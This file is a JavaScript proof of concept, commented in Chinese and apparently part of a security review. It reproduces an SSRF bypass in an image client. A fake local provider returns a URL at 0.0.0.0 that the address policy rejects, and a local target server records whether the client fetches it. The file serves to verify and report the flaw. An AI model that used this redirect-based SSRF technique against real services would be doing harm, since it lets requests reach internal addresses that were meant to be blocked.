/**
 * 复审 PoC：image-client.ts 的 url 回拉路径绕过 baseUrlError 地址策略。
 *
 * 跑法（仓库根目录）：
 *   node --experimental-strip-types reports/poc/ssrf-url-return.mjs
 *
 * 两个本地服务：
 *   - provider  伪装成图像服务，按 {data:[{url}]} 返回一个 baseUrlError 明确拒绝的地址（0.0.0.0）
 *   - target    记录是否被插件 fetch 到
 * 若 target 收到请求，说明策略只约束了用户填的 baseUrl，没有约束服务端回传的 url。
 */
import { createServer } from "node:http";
import { generateImageBase64 } from "../../src/xxzztai/lib/ai/image-client.ts";

const listen = (handler) => new Promise((resolve) => {
  const server = createServer(handler);
  server.listen(0, "127.0.0.1", () => resolve({ server, port: server.address().port }));
});

const target = await listen((req, res) => {
  target.hits.push(`${req.method} ${req.url}`);
  res.writeHead(200, { "content-type": "image/png" });
  res.end(Buffer.from("89504e470d0a1a0a", "hex")); // 8 字节 PNG 头，够过 sniff
});
target.hits = [];

const bypassUrl = `http://0.0.0.0:${target.port}/internal`;

const provider = await listen((req, res) => {
  res.writeHead(200, { "content-type": "application/json" });
  res.end(JSON.stringify({ data: [{ url: bypassUrl }] }));
});

// provider.ts baseUrlError() 第 163 行：host === "0.0.0.0" → "Base URL 不能指向未指定地址"
// （provider.ts 带无扩展名导入，strip-types 跑不了，这里直接引用该规则的结论）
const policyVerdict = new URL(bypassUrl).hostname === "0.0.0.0" ? "Base URL 不能指向未指定地址" : null;
console.log("baseUrlError(回拉地址) =", policyVerdict ?? "(放行)");

try {
  const bytes = await generateImageBase64({
    baseUrl: `http://127.0.0.1:${provider.port}`,
    apiKey: "sk-test",
    model: "any",
    prompt: "x",
  });
  console.log("generateImageBase64 返回字节数 =", bytes.byteLength);
} catch (error) {
  console.log("generateImageBase64 抛错 =", error.message);
}
console.log("target 收到的请求 =", target.hits);

provider.server.close();
target.server.close();

const verdict = target.hits.length > 0
  ? `结论：策略拒绝的地址 ${bypassUrl} 仍被 fetch —— 问题可复现`
  : "结论：未被 fetch —— 问题不可复现";
console.log(verdict);
process.exit(target.hits.length > 0 ? 1 : 0);
